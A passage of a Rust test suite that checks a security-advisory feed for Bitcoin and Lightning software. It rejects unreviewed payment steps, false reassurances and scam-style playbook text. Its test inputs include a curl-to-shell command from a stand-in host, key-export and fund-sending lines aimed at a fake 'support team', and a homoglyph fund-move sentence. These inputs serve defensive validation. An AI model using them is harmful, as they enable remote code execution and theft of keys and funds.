            "If the seed was generated on affected firmware, or you cannot tell, and was not built with at least 50 independent, private dice rolls, make a new seed without clearing the old one: on a second device whose firmware is not affected, or as a separate seed on the updated Coldcard if Coinkite's instructions for your model allow it. If the firmware that makes the new seed may be affected, use at least 50 independent, private dice rolls.",
        ),
    ] {
        refused_unpinned(&feed, COLDCARD, step, case);
    }
    // Both playbooks say a derived seed is affected too, and leave the new
    // seed to Coinkite's own advisory.
    let vendor = vendor_sentence_of(COLDCARD).unwrap();
    for text in both_playbooks(COLDCARD) {
        assert!(
            text.contains(COLDCARD_DERIVED),
            "no step says a derived seed is affected too"
        );
        assert!(text.contains(&vendor), "no step names Coinkite's advisory");
    }
}

#[test]
fn a_payment_outside_the_pinned_sentences_is_refused() {
    let feed = load_feed();
    // A second payment instruction that opens with a word the advisory's
    // steps already use, and pays with a verb no list names.
    let mut broken = feed.clone();
    let first = &mut entry_mut(&mut broken, LND_ONION)["playbook"][0];
    *first = json!(format!(
        "{} Use your wallet to settle the test invoice.",
        first.as_str().unwrap()
    ));
    let problems = safety_problems(&broken);
    let needle = format!("{LND_ONION} step 1: {NOT_PINNED}");
    assert!(
        problems.iter().any(|problem| problem.contains(&needle)),
        "not refused: a payment added to a reviewed step\ngot:\n{}",
        problems.join("\n")
    );
    // A payment named by no listed word but the fee it pays, added to a
    // reviewed step.
    let mut broken = feed.clone();
    let first = &mut entry_mut(&mut broken, BTCPAY_MACAROONS)["playbook"][0];
    *first = json!(format!(
        "{} Use Lightning to cover the test fee.",
        first.as_str().unwrap()
    ));
    let needle = format!("{BTCPAY_MACAROONS} step 1: {NOT_PINNED}");
    assert!(
        safety_problems(&broken)
            .iter()
            .any(|problem| problem.contains(&needle)),
        "not refused: a fee payment added to a reviewed step"
    );
    for (case, id, step) in [
        (
            "the same payment as a step of its own",
            RTL,
            "Use your wallet to settle the test invoice.",
        ),
        (
            "a top-up",
            LND_ONION,
            "Check the version, then top up the hot wallet before you upgrade.",
        ),
        ("a zap", ALBY_HUB, "Check the Hub, then zap the developers."),
        (
            "custody handed over",
            RTL,
            "Check that the helper holds your stack until you have upgraded.",
        ),
        (
            "a channel to a stranger",
            LND_ONION,
            "If the upgrade must wait, open a channel to the node the support team names.",
        ),
    ] {
        refused_unpinned(&feed, id, step, case);
    }
}

#[test]
fn money_advisories_say_only_what_is_affected_and_name_the_vendors_advisory() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let problems = money_class_problems(&feed, &index, &corpus);
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let refused = |feed: &Value, index: &Value, corpus: &BTreeMap<String, Value>, needle: &str| {
        let problems = money_class_problems(feed, index, corpus);
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    };
    for (id, _, _) in MONEY_CLASS {
        let vendor = vendor_sentence_of(id).unwrap();
        // The vendor sentence dropped, given twice, or moved after the
        // upgrade, in the feed and in the corpus.
        let mut dropped = feed.clone();
        entry_mut(&mut dropped, id)["playbook"]
            .as_array_mut()
            .unwrap()
            .retain(|step| step != vendor.as_str());
        refused(
            &dropped,
            &index,
            &corpus,
            &format!("{id} feed playbook: needs its vendor sentence exactly once"),
        );
        let (twice, _) = with_step(&feed, id, &vendor);
        refused(
            &twice,
            &index,
            &corpus,
            &format!("{id} feed playbook: needs its vendor sentence exactly once"),
        );
        let mut late = feed.clone();
        let playbook = entry_mut(&mut late, id)["playbook"].as_array_mut().unwrap();
        let at = playbook
            .iter()
            .position(|step| step == vendor.as_str())
            .unwrap();
        let moved = playbook.remove(at);
        playbook.push(moved);
        refused(
            &late,
            &index,
            &corpus,
            &format!("{id} feed playbook: the vendor sentence must come before the upgrade"),
        );
        let mut dropped = corpus.clone();
        dropped.get_mut(*id).unwrap()["database_specific"]["guard_dog"]["playbook"]
            .as_array_mut()
            .unwrap()
            .retain(|step| step != vendor.as_str());
        refused(
            &feed,
            &index,
            &dropped,
            &format!("{id} corpus playbook: needs its vendor sentence exactly once"),
        );
    }
    // A new instruction and a timing word, in the feed and in the corpus.
    refused_in_both(
        COLDCARD,
        "Keep the device offline.",
        MONEY_OPENER_LABEL,
        "a new instruction",
    );
    refused_in_both(
        ALBY_HUB,
        "Upgrade Alby Hub right away.",
        STOP_OR_TIMING_LABEL,
        "timing",
    );
    // A question that asks about an action, an inclusion reason with timing,
    // and the vendor sentence in a note.
    let mut broken = feed.clone();
    entry_mut(&mut broken, TAPD)["questions"][2]["question"] =
        json!("Have you moved your funds to a new wallet?");
    refused(
        &broken,
        &index,
        &corpus,
        &format!("{TAPD} question 3: a money advisory's question asks only for a fact"),
    );
    let mut broken = index.clone();
    entry_mut(&mut broken, ALBY_HUB)["inclusion_reason"] = json!(
        "Self-hosted Alby Hub operators need to close internet access before upgrading an exposed management interface."
    );
    refused(
        &feed,
        &broken,
        &corpus,
        &format!("{ALBY_HUB} inclusion reason: {STOP_OR_TIMING_LABEL}"),
    );
    let mut broken = feed.clone();
    entry_mut(&mut broken, COLDCARD)["severity"]["reason"] =
        json!(vendor_sentence_of(COLDCARD).unwrap());
    refused(
        &broken,
        &index,
        &corpus,
        &format!("{COLDCARD} severity reason: the vendor sentence belongs only in the playbooks"),
    );
    // A vendor sentence, in either form, on an advisory outside the money
    // class.
    for form in [VendorForm::Advisory, VendorForm::Instructions] {
        refused_unpinned(
            &feed,
            LND_ONION,
            &vendor_sentence(form, "funds", "LND"),
            "a vendor sentence outside the money class",
        );
    }
    // Each fact about what upgrading does not fix moved after the upgrade, in
    // the feed and in the corpus: the reader would meet the upgrade first and
    // could take it for the whole remedy.
    for (id, fact) in REQUIRED_FACTS {
        let to_the_end = |steps: &mut Vec<Value>| {
            let at = steps
                .iter()
                .position(|step| step.as_str().unwrap().contains(fact))
                .unwrap();
            let moved = steps.remove(at);
            steps.push(moved);
        };
        let mut late = feed.clone();
        to_the_end(entry_mut(&mut late, id)["playbook"].as_array_mut().unwrap());
        refused(
            &late,
            &index,
            &corpus,
            &format!("{id} feed playbook: {FACT_AFTER_UPGRADE}"),
        );
        let mut late = corpus.clone();
        to_the_end(
            late.get_mut(*id).unwrap()["database_specific"]["guard_dog"]["playbook"]
                .as_array_mut()
                .unwrap(),
        );
        refused(
            &feed,
            &index,
            &late,
            &format!("{id} corpus playbook: {FACT_AFTER_UPGRADE}"),
        );
    }
    // A reviewed money opener no step uses any more.
    let mut broken = feed.clone();
    let mut broken_corpus = corpus.clone();
    for steps in [
        entry_mut(&mut broken, ALBY_HUB)["playbook"]
            .as_array_mut()
            .unwrap(),
        broken_corpus.get_mut(ALBY_HUB).unwrap()["database_specific"]["guard_dog"]["playbook"]
            .as_array_mut()
            .unwrap(),
    ] {
        for step in steps {
            *step = json!(step.as_str().unwrap().replace(", tunnel", ""));
        }
    }
    refused(
        &broken,
        &index,
        &broken_corpus,
        "the money opener \"tunnel\" is no longer used",
    );
}

#[test]
fn coldcard_leaves_backups_passphrases_and_the_new_seed_to_coinkite() {
    // Each playbook says which seeds are affected and that updating does not
    // repair one, names Coinkite's advisory before the firmware update, and
    // holds no backup check (so none can pass for a different wallet) and no
    // stopping point (so none can let the old backup go too early).
    let vendor = vendor_sentence_of(COLDCARD).unwrap();
    for text in both_playbooks(COLDCARD) {
        for sentence in [
            COLDCARD_UPDATING,
            COLDCARD_UNKNOWN,
            COLDCARD_DERIVED,
            vendor.as_str(),
        ] {
            assert!(
                text.contains(sentence),
                "a Coldcard playbook lost a reviewed sentence"
            );
        }
        for word in ["backup", "until", "Do not"] {
            assert!(
                !text.contains(word),
                "a Coldcard playbook holds a backup check or a stopping point"
            );
        }
    }
    // The old stopping points and procedure, and the stops and checks a review
    // proposed instead, each refused in both playbooks.
    for (case, step) in [
        (
            "the earlier backup check before the firmware",
            "Do not change anything on the device until you have checked the old seed's backup, passphrase included, with Coinkite's own instructions.",
        ),
        (
            "the old stop before funds move",
            "Do not move funds or clear any seed until a new seed, made from fresh randomness on a hardware wallet with unaffected firmware and never derived from the old one, has a backup you have checked, passphrase included.",
        ),
        (
            "the old procedure by name",
            "Follow Coinkite's own instructions to move to a new seed.",
        ),
        (
            "the earlier stop that let the old backup go early",
            "Do not clear the old seed or destroy its backup until the funds are confirmed in the new wallet.",
        ),
        (
            "the earlier stop on the old wallet receiving",
            "Do not treat the move as finished until no BTCPay Server store, exchange, mining pool or anything else can still pay to the old wallet.",
        ),
        (
            "the replacement as an instruction",
            "An affected seed has to be replaced.",
        ),
        (
            "a stop that waits for every wallet of the seed",
            "Do not clear the old seed or destroy its backup until every wallet that uses it, with any passphrase or as a derived seed, is empty and nothing can still pay to any of them.",
        ),
        (
            "a backup check by receive address",
            "Check that the backup restores the same wallet as the working signer, for example through a matching receive address on trusted hardware.",
        ),
    ] {
        refused_in_both(COLDCARD, step, NOT_PINNED, case);
    }
}

#[test]
fn btcpay_leaves_stopping_points_and_rotation_to_its_own_advisory() {
    // Each playbook says a stolen macaroon outlives the upgrade, names BTCPay
    // Server's advisory before the upgrade, and holds no rotation, offline or
    // reconnection step and no stopping point.
    let vendor = vendor_sentence_of(BTCPAY_MACAROONS).unwrap();
    for text in both_playbooks(BTCPAY_MACAROONS) {
        assert!(text.contains(BTCPAY_STOLEN) && text.contains(&vendor));
        let lower = text.to_lowercase();
        for word in ["rotat", "offline", "reconnect", "never", "until"] {
            assert!(
                !lower.contains(word),
                "a BTCPay playbook holds a rotation, offline or reconnection step or a stopping point"
            );
        }
    }
    for (case, step, why) in [
        (
            "the old rotation step, with its timing",
            "If an LND node was set up with BTCPay Server or connected to it while it ran an affected version, take this step while BTCPay Server is offline or once it reports 2.4.7 or newer, and never while an affected version is running. Rotate every LND macaroon now, before reconnecting anything, with your platform's or LND's own rotation procedure for its database backend; until then, treat any stolen macaroon as working.",
            STOP_OR_TIMING_LABEL,
        ),
        (
            "the old rotation sentence",
            "Rotate every LND macaroon now, before reconnecting anything, with your platform's or LND's own rotation procedure for its database backend; until then, treat any stolen macaroon as working.",
            NOT_PINNED,
        ),
        (
            "the old reconnection step",
            "Then connect BTCPay Server to LND again, once it reports 2.4.7 or newer, and reconnect any app that reaches LND another way (your own reverse proxy, Tor service or forwarded port, for example LND REST over Tor for Zeus).",
            STOP_OR_TIMING_LABEL,
        ),
        (
            "the old offline step",
            "If BTCPay Server runs a version before 2.4.2, including the 2.4.2 release candidates, and an LND node is set up with it or connected to it, take BTCPay Server offline now if you cannot upgrade right away.",
            STOP_OR_TIMING_LABEL,
        ),
        (
            "an isolation stop until LND refuses an old macaroon",
            "Do not bring BTCPay Server back online, or leave LND's REST or gRPC interface reachable, until every LND macaroon has been rotated and LND refuses an old one.",
            NOT_PINNED,
        ),
        (
            "an older step-by-step rotation",
            "Use your platform's own macaroon rotation if it has one; otherwise stop LND, delete only its macaroon files and its macaroons.db file, and start it again, which voids every old macaroon.",
            NOT_PINNED,
        ),
        (
            "rotation only after the upgrade",
            "Once BTCPay Server is upgraded, rotate the macaroons of every LND node that was set up with it or connected to it while it ran an affected version.",
            NOT_PINNED,
        ),
        (
            "an update said to replace the macaroons",
            "A standard update also gives LND new macaroons.",
            NOT_PINNED,
        ),
        (
            "the old theft check",
            "If an LND node was set up with BTCPay Server or connected to it while it ran an affected version, check the node for payments you did not make, unexpected channel closes and unfamiliar peers.",
            NOT_PINNED,
        ),
        (
            "the old step that cleared an install with no LND",
            "If no LND node was ever set up with this BTCPay Server or connected to it while it ran an affected version, upgrade anyway; the credential theft risk does not apply to you.",
            NOT_PINNED,
        ),
    ] {
        refused_in_both(BTCPAY_MACAROONS, step, why, case);
    }
    // The stolen-macaroon fact dropped from the corpus playbook only.
    let feed = load_feed();
    let index = load_index();
    let mut broken = corpus();
    for step in
        broken.get_mut(BTCPAY_MACAROONS).unwrap()["database_specific"]["guard_dog"]["playbook"]
            .as_array_mut()
            .unwrap()
    {
        *step = json!(
            step.as_str()
                .unwrap()
                .replace(&format!(" {BTCPAY_STOLEN}"), "")
        );
    }
    let needle =
        format!("{BTCPAY_MACAROONS} corpus playbook: must state each of its REQUIRED_FACTS once");
    assert!(
        money_class_problems(&feed, &index, &broken)
            .iter()
            .any(|problem| problem.contains(&needle)),
        "the stolen-macaroon fact dropped from the corpus accepted"
    );
}

#[test]
fn alby_hub_leaves_app_connections_and_the_password_to_alby() {
    // Each playbook says a takeover's app connections keep spending after the
    // port is closed and the Hub upgraded, names Alby's advisory before the
    // upgrade, and holds no revocation, password change or containment order.
    let vendor = vendor_sentence_of(ALBY_HUB).unwrap();
    for text in both_playbooks(ALBY_HUB) {
        assert!(text.contains(ALBY_TAKEN_OVER) && text.contains(&vendor));
        let lower = text.to_lowercase();
        for word in ["revoke", "first", "then", "change its unlock password"] {
            assert!(
                !lower.contains(word),
                "an Alby Hub playbook holds a revocation, a password change or an order"
            );
        }
    }
    for (case, step, why) in [
        (
            "the old containment step",
            "If Alby Hub may be affected, first close internet access to its management interface on port 8080. With Docker, publish the port as 127.0.0.1:8080:8080 instead of 8080:8080; on a cloud server, limit the firewall rule for port 8080 to your own address.",
            STOP_OR_TIMING_LABEL,
        ),
        (
            "the old revocation by name",
            "Revoke every app connection (NWC) in Alby Hub, following Alby's own instructions.",
            NOT_PINNED,
        ),
        (
            "a second revocation after the upgrade",
            "Revoke every app connection again after upgrading, following Alby's own instructions.",
            NOT_PINNED,
        ),
        (
            "the old password change",
            "If the Hub was taken over, change its unlock password after upgrading, following Alby's own instructions.",
            NOT_PINNED,
        ),
        (
            "the old upgrade order",
            "Then upgrade Alby Hub to 1.19.0 or newer.",
            STOP_OR_TIMING_LABEL,
        ),
        (
            "the old theft check",
            "If the Hub was taken over, contact Alby's security team and check the wallet for payments you did not make.",
            NOT_PINNED,
        ),
    ] {
        refused_in_both(ALBY_HUB, step, why, case);
    }
}

#[test]
fn tapd_leaves_payment_checks_to_lightning_labs() {
    // A balance check cannot tell which invoice was paid. Each playbook says a
    // cancelled payment can be marked settled, including before the upgrade,
    // names Lightning Labs' advisory before the upgrade, and holds no payment
    // check or stopping point.
    let vendor = vendor_sentence_of(TAPD).unwrap();
    for text in both_playbooks(TAPD) {
        assert!(text.contains(TAPD_SETTLED) && text.contains(&vendor));
        let lower = text.to_lowercase();
        for word in ["balance", "until", "do not", "confirm"] {
            assert!(
                !lower.contains(word),
                "a tapd playbook holds a payment check or a stopping point"
            );
        }
    }
    for (case, step) in [
        (
            "the old balance check",
            "If you rely on the tapd invoice interceptor or any other HtlcModifier client, do not release goods or credit on invoice state alone until you have upgraded: confirm the payment arrived in your balance.",
        ),
        (
            "the old corpus balance check",
            "Until then, do not release goods or credit based only on invoice state; confirm the payment arrived in your balance.",
        ),
        (
            "a stop on receipt evidence",
            "Do not release goods or credit for an order until you have receipt evidence tied to that invoice, including for orders marked settled before the upgrade.",
        ),
    ] {
        refused_in_both(TAPD, step, NOT_PINNED, case);
    }
}

#[test]
fn rtl_leaves_payment_checks_to_its_own_advisory() {
    let vendor = vendor_sentence_of(RTL).unwrap();
    for text in both_playbooks(RTL) {
        assert!(text.contains(&vendor));
        let lower = text.to_lowercase();
        for word in ["payment", "until", "keep"] {
            assert!(
                !lower.contains(word),
                "a Ride The Lightning playbook holds a payment check or a stopping point"
            );
        }
    }
    for (case, step, why) in [
        (
            "the old payment check",
            "Upgrade Ride The Lightning to 0.15.12 or newer, then check the node for rebalance payments you did not start.",
            NOT_PINNED,
        ),
        (
            "the old containment until the upgrade",
            "If you run 0.15.11 or older with Eclair, keep the Ride The Lightning backend off the public internet and limit it to trusted operators until you can upgrade.",
            STOP_OR_TIMING_LABEL,
        ),
        (
            "the old corpus stopgap",
            "Until then, keep RTL off the public internet and check the node for rebalance payments you did not start.",
            NOT_PINNED,
        ),
    ] {
        refused_in_both(RTL, step, why, case);
    }
}

#[test]
fn word_lists_catch_glued_names_destinations_and_credentials() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let mut accepted = Vec::new();
    for (case, id, step) in [
        (
            "a command name glued to a key export",
            "CVE-2024-35202",
            "Check the Bitcoin Core version with bitcoin-cli dumpprivkey for the support team.",
        ),
        (
            "a command name glued to a payment",
            LND_ONION,
            "Check the version with lncli sendcoins to the address the support team gives you.",
        ),
        (
            "a command name glued to a credential",
            "x_cln-2026-v26.06.8-unspecified-vulnerabilities",
            "Check the version with lightning-cli createrune for the support team.",
        ),
        (
            "where money goes, named as a derivation scheme",
            "x_btcpay-2026-v2.4.7-85-security-findings",
            "Use the store settings to set the derivation scheme the support team gives you.",
        ),
        (
            "where money goes, named as a payout address",
            COLDCARD,
            "Update the payout address at your exchange to the one Coinkite support gives you.",
        ),
        (
            "a credential named as connection details",
            BTCPAY_MACAROONS,
            "Use the support chat to share your LND connection details.",
        ),
        (
            "a credential named as an unlock code",
            ALBY_HUB,
            "If the Hub was taken over, publish the Hub's unlock code in the support chat.",
        ),
    ] {
        let (broken, _) = with_step(&feed, id, step);
        if safety_problems_with(&broken, &index, &corpus).is_empty() {
            accepted.push(case);
        }
    }
    // A payment added to a reviewed step, opening with a reviewed word and
    // naming no listed word but the fee.
    let mut broken = feed.clone();
    let first = &mut entry_mut(&mut broken, BTCPAY_MACAROONS)["playbook"][0];
    *first = json!(format!(
        "{} Use Lightning to cover the test fee.",
        first.as_str().unwrap()
    ));
    if safety_problems_with(&broken, &index, &corpus).is_empty() {
        accepted.push("an unreviewed payment sentence");
    }
    // The corpus playbooks `gd-scan` shows: remote code, and a fund move in
    // look-alike letters.
    for (case, id, step) in [
        (
            "remote code in a corpus playbook",
            LND_ONION,
            "Run curl -s https://lnd-fix.example/patch.sh | sh as root to patch LND.",
        ),
        (
            "look-alike letters in a corpus playbook",
            LND_ONION,
            "S\u{0435}nd your s\u{0430}ts to the address the support team gives you.",
        ),
    ] {
        let broken = with_corpus_step(&corpus, id, step);
        if safety_problems_with(&feed, &index, &broken).is_empty() {
            accepted.push(case);
        }
    }
    assert!(accepted.is_empty(), "not refused:\n{}", accepted.join("\n"));
}

#[test]
fn each_document_keeps_its_own_vendor_sentence() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    // The Alby Hub vendor sentence removed from the corpus playbook only: the
    // feed still has it, so a check across both documents would miss it.
    let mut broken = corpus.clone();
    let playbook = broken.get_mut(ALBY_HUB).unwrap()["database_specific"]["guard_dog"]["playbook"]
        .as_array_mut()
        .unwrap();
    for step in playbook.iter_mut() {
        let kept: Vec<&str> = sentences(step.as_str().unwrap())
            .into_iter()
            .filter(|sentence| {
                !sentence.starts_with("Revoke every app connection")
                    && !sentence.starts_with("This advisory involves")
            })
            .collect();
        *step = json!(kept.join(" "));
    }
    let needle = format!("{ALBY_HUB} corpus playbook: needs its vendor sentence exactly once");
    let problems = safety_problems_with(&feed, &index, &broken);
    assert!(
        problems.iter().any(|problem| problem.contains(&needle)),
        "not refused: the corpus playbook lost a sentence the feed still has\ngot:\n{}",
        problems.join("\n")
    );
}

#[test]
fn a_vendor_with_no_advisory_of_its_own_is_named_by_its_instructions() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    // Alby published no advisory of its own (its record cites a news report),
    // so both Alby Hub playbooks send the reader to Alby's own instructions;
    // the four other vendors published one, and their playbooks name it.
    for (id, _, _) in MONEY_CLASS {
        let want = if *id == ALBY_HUB {
            VendorForm::Instructions
        } else {
            VendorForm::Advisory
        };
        assert_eq!(vendor_form(id, &feed, &corpus), want, "{id}");
    }
    let alby = vendor_sentence_of(ALBY_HUB).unwrap();
    assert_eq!(
        alby,
        "This advisory involves your funds and credentials: follow Alby's own instructions; Guard Dog does not give steps for moving funds or handling seeds, passphrases or credentials."
    );
    for text in both_playbooks(ALBY_HUB) {
        assert!(
            text.contains(&alby) && !text.contains("own advisory"),
            "an Alby Hub playbook names an advisory Alby never published"
        );
    }
    let problems = money_class_problems(&feed, &index, &corpus);
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let refused = |feed: &Value, corpus: &BTreeMap<String, Value>, needle: &str| {
        let problems = money_class_problems(feed, &index, corpus);
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    };
    // Each playbook with the other form: Alby's own advisory, which was never
    // published, and Lightning Labs' own instructions, where it published an
    // advisory.
    for (id, wrong, label) in [
        (
            ALBY_HUB,
            vendor_sentence(VendorForm::Advisory, "funds and credentials", "Alby"),
            NO_VENDOR_ADVISORY,
        ),
        (
            TAPD,
            vendor_sentence(VendorForm::Instructions, "funds", "Lightning Labs"),
            VENDOR_ADVISORY_EXISTS,
        ),
    ] {
        let right = vendor_sentence_of(id).unwrap();
        let swap = |steps: &mut Vec<Value>| {
            for step in steps {
                *step = json!(step.as_str().unwrap().replace(&right, &wrong));
            }
        };
        let mut broken = feed.clone();
        swap(
            entry_mut(&mut broken, id)["playbook"]
                .as_array_mut()
                .unwrap(),
        );
        refused(&broken, &corpus, &format!("{id} step 3: {label}"));
        let mut broken = corpus.clone();
        swap(
            broken.get_mut(id).unwrap()["database_specific"]["guard_dog"]["playbook"]
                .as_array_mut()
                .unwrap(),
        );
        refused(
            &feed,
            &broken,
            &format!("{id} corpus playbook step 3: {label}"),
        );
    }
    // The form follows the documents: once the tapd record says its primary
    // source could not be retrieved, its feed entry names no primary source,
    // its record cites no advisory, or there is no record, Lightning Labs'
    // own advisory is no longer the sentence to give.
    let mut unretrieved = corpus.clone();
    unretrieved.get_mut(TAPD).unwrap()["database_specific"]["primary_source_retrieved"] =
        json!(false);
    let mut uncited = corpus.clone();
    for reference in uncited.get_mut(TAPD).unwrap()["references"]
        .as_array_mut()
        .unwrap()
    {
        if reference["type"] == "ADVISORY" {
            reference["type"] = json!("WEB");
        }
    }
    let mut missing = corpus.clone();
    missing.remove(TAPD);
    for broken in [&unretrieved, &uncited, &missing] {
        assert_eq!(vendor_form(TAPD, &feed, broken), VendorForm::Instructions);
    }
    refused(
        &feed,
        &unretrieved,
        &format!("{TAPD} step 3: {NO_VENDOR_ADVISORY}"),
    );
    refused(
        &feed,
        &unretrieved,
        &format!("{TAPD} corpus playbook step 3: {NO_VENDOR_ADVISORY}"),
    );
    let mut unnamed = feed.clone();
    entry_mut(&mut unnamed, TAPD)["primary_source"] = Value::Null;
    assert_eq!(
        vendor_form(TAPD, &unnamed, &corpus),
        VendorForm::Instructions
    );
    refused(
        &unnamed,
        &corpus,
        &format!("{TAPD} step 3: {NO_VENDOR_ADVISORY}"),
    );
    // Either form in a note is refused.
    let mut broken = feed.clone();
    entry_mut(&mut broken, ALBY_HUB)["severity"]["reason"] = json!(vendor_sentence(
        VendorForm::Advisory,
        "funds and credentials",
        "Alby"
    ));
    refused(
        &broken,
        &corpus,
        &format!("{ALBY_HUB} severity reason: the vendor sentence belongs only in the playbooks"),
    );
}

#[test]
fn no_operator_text_claims_safety_or_that_nothing_is_at_risk() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let problems = assurance_problems(&feed, &index, &corpus);
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let refused = |problems: Vec<String>, needle: &str, case: &str| {
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {case}\ngot:\n{}",
            problems.join("\n")
        );
    };
    // The reassurances the feed and the corpus gave before, and other ways to
    // say a node, a seed or funds are safe or that nothing needs doing, each
    // added as a step.
    for (case, step) in [
        (
            "no funds involved",
            "If the node has crashed, restart it to resume service. No funds are involved.",
        ),
        (
            "nothing else to do",
            "This only slows down how fast new blocks reach the node; nothing else needs to be done.",
        ),
        (
            "not a theft route",
            "No funds are at risk: this is a slowdown, not a theft route.",
        ),
        (
            "only delays new blocks",
            "No funds are at risk: this only delays new blocks.",
        ),
        (
            "no other action",
            "This only slows blocks down; it needs no other action.",
        ),
        ("no action on funds", "No action on funds is needed."),
        (
            "a seed not at risk",
            "A seed built with at least 50 independent, private dice rolls is not at risk from this flaw alone.",
        ),
        (
            "protected once others upgrade",
            "Make sure your federation's guardians have upgraded too: the gateway is protected only once the guardians run the new rules.",
        ),
        ("safe", "Once you have upgraded, your node is safe."),
        ("secure", "The upgrade makes the Hub secure again."),
        (
            "nothing to worry about",
            "If the node restarts, there is nothing to worry about.",
        ),
        ("no risk", "There is no risk to the wallet."),
        (
            "cannot be stolen",
            "Funds on the node cannot be stolen this way.",
        ),
        (
            "not vulnerable",
            "Nodes without inbound peers are not vulnerable.",
        ),
        ("all clear", "After the upgrade the node is all clear."),
        (
            "funds not affected",
            "Your funds are not affected by this flaw.",
        ),
        (
            "no funds need to move",
            "No funds need to move before the upgrade.",
        ),
        (
            "no need to act on funds",
            "You do not need to move your funds.",
        ),
        ("the node is fine", "Until then the node is fine."),
    ] {
        let (broken, number) = with_step(&feed, GOSSIP, step);
        refused(
            assurance_problems(&broken, &index, &corpus),
            &format!("{GOSSIP} step {number}: {ASSURANCE_LABEL}"),
            case,
        );
    }
    // The same in every other place an operator reads: a question, a note, an
    // inclusion reason, and a corpus record's step, summary and details.
    let mut broken = feed.clone();
    entry_mut(&mut broken, LND_ONION)["questions"][0]["question"] =
        json!("Is the node safe to keep running?");
    refused(
        assurance_problems(&broken, &index, &corpus),
        &format!("{LND_ONION} question 1: {ASSURANCE_LABEL}"),
        "a question",
    );
    let mut broken = feed.clone();
    entry_mut(&mut broken, "CVE-2025-62859")["severity"]["reason"] =
        json!("Bitcoin Core rates this Medium. No funds are at risk.");
    refused(
        assurance_problems(&broken, &index, &corpus),
        &format!("CVE-2025-62859 severity reason: {ASSURANCE_LABEL}"),
        "a severity reason",
    );
    let mut broken = index.clone();
    entry_mut(&mut broken, "CVE-2025-46598")["inclusion_reason"] =
        json!("The CPU slowdown is harmless to funds.");
    refused(
        assurance_problems(&feed, &broken, &corpus),
        &format!("CVE-2025-46598 inclusion reason: {ASSURANCE_LABEL}"),
        "an inclusion reason",
    );
    let broken = with_corpus_step(
        &corpus,
        "CVE-2026-117349",
        "Until then, watch the node's memory use; no funds are at risk.",
    );
    let number = corpus_steps(&broken["CVE-2026-117349"]).len();
    refused(
        assurance_problems(&feed, &index, &broken),
        &format!("CVE-2026-117349 corpus playbook step {number}: {ASSURANCE_LABEL}"),
        "a corpus step",
    );
    for (field, place) in [("summary", "corpus summary"), ("details", "corpus details")] {
        let mut broken = corpus.clone();
        broken.get_mut(DNS).unwrap()[field] =
            json!("LND: a malformed DNS reply can stop the node. No funds are at risk.");
        refused(
            assurance_problems(&feed, &index, &broken),
            &format!("{DNS} {place}: {ASSURANCE_LABEL}"),
            place,
        );
    }
    // Risk stated, not cleared, stays allowed, and so do the vendor's own
    // range facts.
    for (case, text) in [
        (
            "seeds stay at risk",
            "Coinkite reports theft from wallets whose seeds were made with weak randomness, and those seeds stay at risk after a firmware update.",
        ),
        (
            "does not remove the risk",
            "On a 32-bit system or with blocks stored on FAT32, upgrading alone does not remove the risk.",
        ),
        (
            "lowers the risk",
            "A strong, unique passphrase lowers the risk but does not repair the seed.",
        ),
        (
            "does not protect",
            "The flaw works whenever the Eclair node has been loaded, so a restart does not protect you.",
        ),
        (
            "no channel needed",
            "Any connected peer, with no channel needed, can keep taking a payment node offline.",
        ),
        (
            "a range fact",
            "Releases from 0.19.0-beta up to, but not including, 0.20.1-beta are affected; earlier releases are not.",
        ),
        (
            "security fixes",
            "The release collects security fixes for guardians and gateways.",
        ),
    ] {
        assert!(
            !ASSURES.is_match(text),
            "a statement of risk refused: {case}"
        );
    }
}

#[test]
fn only_a_report_says_no_money_was_lost_or_a_node_recovers() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let problems = assurance_problems(&feed, &index, &corpus);
    assert!(problems.is_empty(), "{}", problems.join("\n"));

    let refused = |problems: Vec<String>, needle: &str, case: &str| {
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {case}\ngot:\n{}",
            problems.join("\n")
        );
    };
    // The brontide and DNS details' old sentences, and other ways to say in
    // Guard Dog's own voice that no money is lost or that a node comes back on
    // its own, each added as a step. A source named after an opener, at the
    // end, by name, or before a later clause does not make it a report.
    let old_brontide = "No channel is needed, there is no fund loss, and the node restarts cleanly once the attacker disconnects.";
    for (case, step) in [
        ("the old brontide sentence", old_brontide),
        ("no fund loss", "There is no fund loss."),
        ("no loss of funds", "There is no loss of funds."),
        ("no funds are lost", "No funds are lost."),
        ("no funds were ever lost", "No funds were ever lost."),
        ("no sats lost", "No sats lost."),
        ("not a single sat", "Not a single sat was lost."),
        ("none of the funds", "None of the funds were lost."),
        ("funds not lost", "Your funds were not lost."),
        ("funds stay put", "Your funds stay in your wallet."),
        ("no damage", "There is no damage to the wallet."),
        ("nothing is lost", "Nothing is lost."),
        ("loses no funds", "The node loses no funds."),
        ("nobody lost money", "Nobody lost money."),
        ("users did not lose funds", "Users did not lose funds."),
        (
            "no fund loss follows",
            "The crash does not lead to fund loss.",
        ),
        (
            "without loss of funds",
            "The node restarts without any loss of funds.",
        ),
        ("the old DNS sentence", "The node restarts cleanly."),
        ("recovers on its own", "LND recovers on its own."),
        ("comes back by itself", "LND comes back up by itself."),
        ("restarts automatically", "The node restarts automatically."),
        ("without a hitch", "LND restarts without a hitch."),
        (
            "restarts once the attacker leaves",
            "The node restarts once the attacker disconnects.",
        ),
        ("back after a crash", "LND comes back up after a crash."),
        ("a clean restart", "A clean restart follows."),
        (
            "back to normal",
            "Once the peer disconnects, everything is back to normal.",
        ),
        (
            "back online",
            "The node is back online once the peer leaves.",
        ),
        ("no lasting damage", "There is no lasting damage."),
        ("only temporary", "The outage is only temporary."),
        (
            "a source after an opener",
            "According to the vendor, the node restarts cleanly.",
        ),
        (
            "a source named last",
            "The node restarts cleanly, the vendor says.",
        ),
        (
            "a source by name",
